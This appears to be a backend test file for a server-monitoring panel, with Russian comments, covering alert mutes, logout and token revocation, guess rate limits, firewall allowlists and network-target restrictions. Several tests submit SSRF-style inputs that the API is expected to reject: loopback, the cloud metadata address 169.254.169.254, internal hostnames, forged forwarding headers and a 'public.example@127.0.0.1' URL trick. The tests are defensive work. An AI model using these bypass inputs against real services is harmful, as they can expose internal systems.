    with open(f"{data}/agent_allow_ips", encoding="utf-8") as fh:
        assert fh.read() == "203.0.113.7\n"


def test_firewall_script_takes_single_addresses():
    from pathlib import Path
    src = (Path(__file__).resolve().parents[2] / "ops" / "agent-firewall-sync.sh").read_text(encoding="utf-8")
    desired = src[src.index("DESIRED=$("):src.index("OPENED=$(")]
    assert "/" not in desired.split("grep -E")[1].split("|")[0] and "\r" not in src


async def test_snooze_web_5xx_whole_kind(client, auth_headers):
    """Снуз "Веб: ошибки 5xx" целиком: паттерн не пропускал цифру в типе."""
    sid, _ = await _server(client, auth_headers, "web-1")
    for kind in ("web_5xx", "web_5xx@2", "web_5xx:shop.example"):
        r = await client.post(f"/api/servers/{sid}/snooze-alert", json={"kind": kind, "hours": 2},
                              headers=auth_headers)
        assert r.status_code == 200, (kind, r.text)


async def test_alert_mute_changes_preserve_other_keys_and_access_scope(client, auth_headers):
    sid, _ = await _server(client, auth_headers, "node-a", "team-a")
    other, _ = await _server(client, auth_headers, "node-b", "team-b")
    editor = await _user(client, auth_headers, "operator", server_groups=["team-a"])
    viewer = await _user(client, auth_headers, "observer", role="viewer", server_groups=["team-a"])
    path = f"/api/servers/{sid}/alert-mutes"
    initial = {"alert_mutes": ["offline", "home:dbdump@old", "home:dockrisk@other"]}
    assert (await client.patch(f"/api/servers/{sid}", json=initial, headers=auth_headers)).status_code == 200
    change = {"add": ["home:dbdump@new", "disk@1"], "replace_same_group": True}
    assert (await client.post(path, json=change, headers=viewer)).status_code == 403
    assert (await client.post(f"/api/servers/{other}/alert-mutes", json=change, headers=editor)).status_code == 404
    for _ in range(2):
        res = await client.post(path, json=change, headers=editor)
        assert res.status_code == 200, res.text
        assert res.json()["alert_mutes"] == ["offline", "home:dockrisk@other", "home:dbdump@new", "disk@1"]
    res = await client.post(path, json={"remove": ["disk@1"]}, headers=editor)
    assert res.json()["alert_mutes"] == ["offline", "home:dockrisk@other", "home:dbdump@new"]


# ---------------------------------------------------------------- вход


async def test_token_of_deleted_user_does_not_fit_new_one(client, auth_headers):
    h = await _user(client, auth_headers, "same", role="viewer")
    uid = (await client.get("/api/auth/me", headers=h)).json()["id"]
    # иначе SQLite отдаст новой учетке тот же номер (последний удаленный); в Postgres номера не повторяются
    await _user(client, auth_headers, "filler", role="viewer")
    assert (await client.delete(f"/api/users/{uid}", headers=auth_headers)).status_code in (200, 204)
    r = await client.post("/api/users", json={"username": "same", "password": PW, "role": "editor"},
                          headers=auth_headers)
    assert r.status_code == 201
    assert (await client.get("/api/auth/me", headers=h)).status_code == 401


async def test_logout_revokes_token(client, auth_headers):
    h = await _user(client, auth_headers, "ed")
    assert (await client.post("/api/auth/logout", headers=h)).status_code == 204
    assert (await client.get("/api/auth/me", headers=h)).status_code == 401


async def test_password_and_2fa_guesses_are_limited(client, auth_headers):
    h = await _user(client, auth_headers, "ed")
    codes = [(await client.post("/api/auth/password", json={"current_password": f"wrong-{i}-xxxxxx",
                                                            "new_password": "fake-another-pass"}, headers=h)).status_code
             for i in range(12)]
    assert codes[0] == 400 and codes[-1] == 429


# ---------------------------------------------------------------- связь между серверами


async def test_links_only_to_fleet(client, auth_headers, monkeypatch):
    """Не админ заводит связь только на подтвержденный внешний адрес сервера парка: IP сервера
    (agent_ip) он правит сам, а имя, hostname и local_ip пишет отчет ноды - через них связь
    уходила на внутренний адрес (сканер сети изнутри ноды)."""
    from app import config

    monkeypatch.setenv("KERVAX_TRUSTED_PROXIES", "172.18.0.5")
    config.get_settings.cache_clear()
    eh = await _user(client, auth_headers, "ed")
    sid, _ = await _server(client, auth_headers, "vpn-in")
    other, oh = await _server(client, auth_headers, "vpn-out")
    rep = _report(hostname="db.internal", local_ip="10.0.0.6")
    hdr = {**oh, "X-Forwarded-For": "203.0.113.9, 172.18.0.5"}
    assert (await client.post("/api/agent/report", json=rep, headers=hdr)).status_code == 200
    r = await client.patch(f"/api/servers/{other}", json={"agent_ip": "10.0.0.5"}, headers=auth_headers)
    assert r.status_code == 200 and r.json()["external_ip"] == "203.0.113.9", r.text
    for host in ("127.0.0.1", "169.254.169.254", "localhost"):
        r = await client.post(f"/api/servers/{sid}/links", json={"host": host, "port": 22}, headers=auth_headers)
        assert r.status_code == 400, host
    for host in ("10.0.0.5", "10.0.0.6", "db.internal", "vpn-out", "10.0.0.7"):
        r = await client.post(f"/api/servers/{sid}/links", json={"host": host, "port": 5432}, headers=eh)
        assert r.status_code == 403, host
    denied = r.json()["detail"]
    r = await client.post(f"/api/servers/{sid}/links", json={"host": "203.0.113.9", "port": 443}, headers=eh)
    assert r.status_code == 201, r.text
    # подтвержденный адрес другого семейства (dual-stack) - тоже адрес парка
    from app.models import Server

    async with client._transport.app.state.session_factory() as s:
        (await s.get(Server, other)).confirmed_ip6 = "2001:db8::9"
        await s.commit()
    r = await client.post(f"/api/servers/{sid}/links", json={"host": "2001:DB8:0::9", "port": 443}, headers=eh)
    assert r.status_code == 201, r.text
    # остальное - через администратора, и отказ об этом говорит
    assert "может создать администратор" in denied
    r = await client.post(f"/api/servers/{sid}/links", json={"host": "10.0.0.5", "port": 5432}, headers=auth_headers)
    assert r.status_code == 201


async def test_links_to_the_address_the_panel_saw_on_default_install(client, auth_headers):
    """Установка по умолчанию (TRUSTED_PROXIES=private): адрес агента не подтвержден, но панель сама
    видела, откуда шли отчеты, - на этот публичный адрес редактор связь заводит. На частный - нет, и
    на адрес, который пришел из IP сервера (агент ходит через прокси) или от пира GRE, - тоже нет:
    их правит сам редактор."""
    from app.models import Server

    eh = await _user(client, auth_headers, "ed")
    sid, _ = await _server(client, auth_headers, "vpn-in")
    other, oh = await _server(client, auth_headers, "vpn-out")
    hdr = {**oh, "X-Forwarded-For": "203.0.113.9, 172.18.0.5"}
    assert (await client.post("/api/agent/report", json=_report(), headers=hdr)).status_code == 200
    factory = client._transport.app.state.session_factory
    async with factory() as s:
        srv = await s.get(Server, other)
        assert (srv.external_ip, srv.external_ip_ok, srv.confirmed_ip4) == ("203.0.113.9", False, "")
    r = await client.post(f"/api/servers/{sid}/links", json={"host": "203.0.113.9", "port": 443}, headers=eh)
    assert r.status_code == 201, r.text

    async def denied(host: str) -> bool:
        r = await client.post(f"/api/servers/{sid}/links", json={"host": host, "port": 8443}, headers=eh)
        return r.status_code == 403
    # агент через прокси: внешний адрес - IP сервера, который задал редактор
    r = await client.patch(f"/api/servers/{other}", json={"agent_ip": "198.51.100.66"}, headers=eh)
    assert r.status_code == 200, r.text
    rep = _report(proxy="socks5://198.51.100.1:1080")
    assert (await client.post("/api/agent/report", json=rep, headers=hdr)).status_code == 200
    async with factory() as s:
        assert (await s.get(Server, other)).external_ip == "198.51.100.66"
    assert await denied("198.51.100.66")
    # туннель GRE: адрес пира
    async with factory() as s:
        srv = await s.get(Server, other)
        srv.last_report = {**srv.last_report, "proxy": "", "gre_path": {"via": "gre", "since": 1}}
        await s.commit()
    assert await denied("198.51.100.66")
    # частный адрес
    async with factory() as s:
        srv = await s.get(Server, other)
        srv.external_ip, srv.last_report = "10.0.0.8", {**srv.last_report, "gre_path": {"via": "direct", "since": 1}}
        await s.commit()
    assert await denied("10.0.0.8")


def test_backup_audit_gb_binary():
    from app import backup_growth
    assert backup_growth.fmt_size(200 * 2**30) == "200 ГБ"

async def test_discovered_adoption_checks_each_network_target(client, auth_headers, monkeypatch):
    from app import net_guard

    async def resolve(host, timeout):
        return ["127.0.0.1"] if host == "internal.example" else ["93.184.216.34"]

    monkeypatch.setattr(net_guard, "_resolve", resolve)
    editor = await _user(client, auth_headers, "network-editor")
    response = await client.post("/api/checks/adopt", headers=editor, json={
        "domains": ["public.example", "internal.example"],
    })
    assert response.status_code == 201, response.text
    result = response.json()
    assert result["created"] == 1
    assert result["items"][0]["check_id"] > 0
    assert result["items"][1]["reason"] == "invalid"
    assert result["items"][1]["problem"] == net_guard.ADMIN_ONLY_TEXT

    response = await client.post("/api/checks", headers=editor, json={
        "name": "TLS target", "type": "cert", "target": "https://public.example@127.0.0.1:443",
    })
    assert response.status_code == 400, response.text
